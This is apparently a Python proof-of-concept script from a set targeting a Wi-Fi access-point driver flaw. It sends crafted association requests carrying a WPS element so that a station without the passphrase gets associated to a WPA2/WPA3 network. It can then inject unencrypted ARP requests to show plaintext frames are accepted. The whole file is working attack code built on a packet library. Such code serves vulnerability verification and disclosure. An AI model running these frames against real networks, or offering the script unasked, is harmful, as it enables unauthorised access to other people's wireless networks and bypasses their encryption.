#!/usr/bin/env python3
"""A WPS element in the association request skips validation of the RSN element.

A station that has never seen the passphrase does Open System authentication and then sends four association
requests from four addresses to a WPA2- or WPA3-protected network:
  A  RSN element (WPA2-PSK)                 expected: refused (status 43 on a WPA3-only network)
  B  RSN element (WPA2-PSK) + WPS element   expected on an affected driver: ACCEPTED (status 0)
  C  no RSN element, WPS element            expected on an affected driver: ACCEPTED (status 0)
  D  no RSN element, no WPS element         expected: refused (status 10)
WPS does not have to be enabled on the access point. With --arp the accepted station (variant C) then sends three
UNENCRYPTED ARP requests; check the access point's ARP and bridge tables for the --sta address afterwards.
"""
import sys, time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def main():
    p = A.base_parser(__doc__)
    p.add_argument('--arp', nargs=2, metavar=('SENDER_IP', 'TARGET_IP'), help='after variant C, send 3 plaintext ARP requests (e.g. 192.168.8.214 192.168.8.1)')
    a = p.parse_args()
    air = A.Air(a); ssid = a.ssid.encode(); base = d.mac(a.sta); air.listen()
    psk = d.rsn(d.AKM_PSK, d.PMF_CAPABLE)
    variants = [('A  RSN(PSK)', psk + d.TAIL), ('B  RSN(PSK) + WPS element', psk + d.TAIL + d.WSC_SHORT),
                ('C  no RSN + WPS element', d.TAIL + d.WSC_SHORT), ('D  no RSN, no WPS element', d.TAIL)]
    accepted = None; used = []; ok = {}
    for n, (name, el) in enumerate(variants):
        sta = base[:5] + bytes([(base[5] + n) & 0xff])
        st = A.open_auth(air, sta); used.append(sta)
        r = A.associate(air, sta, ssid, el, what='association request ' + name[0])
        A.say('%-28s from %s: authentication status %s, association %s' % (
            name, d.macs(sta), st, 'no response seen' if r is None else 'status %d AID %d' % r))
        if name[0] == 'C' and (a.dry_run or (r and r[0] == 0)): accepted = sta
        ok[name[0]] = bool(r and r[0] == 0)
        time.sleep(0.5)
    if not a.dry_run:
        if (ok['B'] or ok['C']) and not ok['D']:
            print('RESULT: affected pattern: the request without any security element (D) is refused, but adding a WPS element (%s) gets accepted'
                  % ' and '.join(k for k in 'BC' if ok[k]) + ('' if ok['A'] else '; the same RSN element without the WPS element (A) is refused'))
        elif ok['D']:
            print('RESULT: inconclusive: this access point accepts an association without any security element (D), so acceptance of B and C '
                  'shows nothing. Access points with WPS switched on commonly do this and then allow only WPS messages. Decide with --arp '
                  '(is unencrypted data accepted?) or with 02_zero_pmk_wps_path.py or 04_preauth_plaintext_data.py')
        else: print('RESULT: not reproduced: no request carrying the WPS element was accepted')
        if ok['A'] and not ok['D']: print('NOTE: A accepted is normal on a network that offers WPA2-PSK; it is refused only on WPA3-only networks')
    if a.arp and accepted:
        sip, tip = [bytes(int(x) for x in s.split('.')) for s in a.arp]
        for k in range(3):
            air.send(d.arp_request(air.bssid, accepted, sip, tip, seq=0x20 + k), 'plaintext ARP request'); time.sleep(0.05)
        time.sleep(0.4)
        A.say('3 unencrypted ARP requests sent from %s (who-has %s tell %s)' % (d.macs(accepted), a.arp[1], a.arp[0]))
        A.say('now check on the access point:  grep -i %s /proc/net/arp ; brctl showmacs br-lan | grep -i %s' % (d.macs(accepted), d.macs(accepted)))
    for sta in used: air.send(d.deauth(air.bssid, sta), 'deauthentication (clean-up)')
    air.close()


if __name__ == '__main__':
    main()
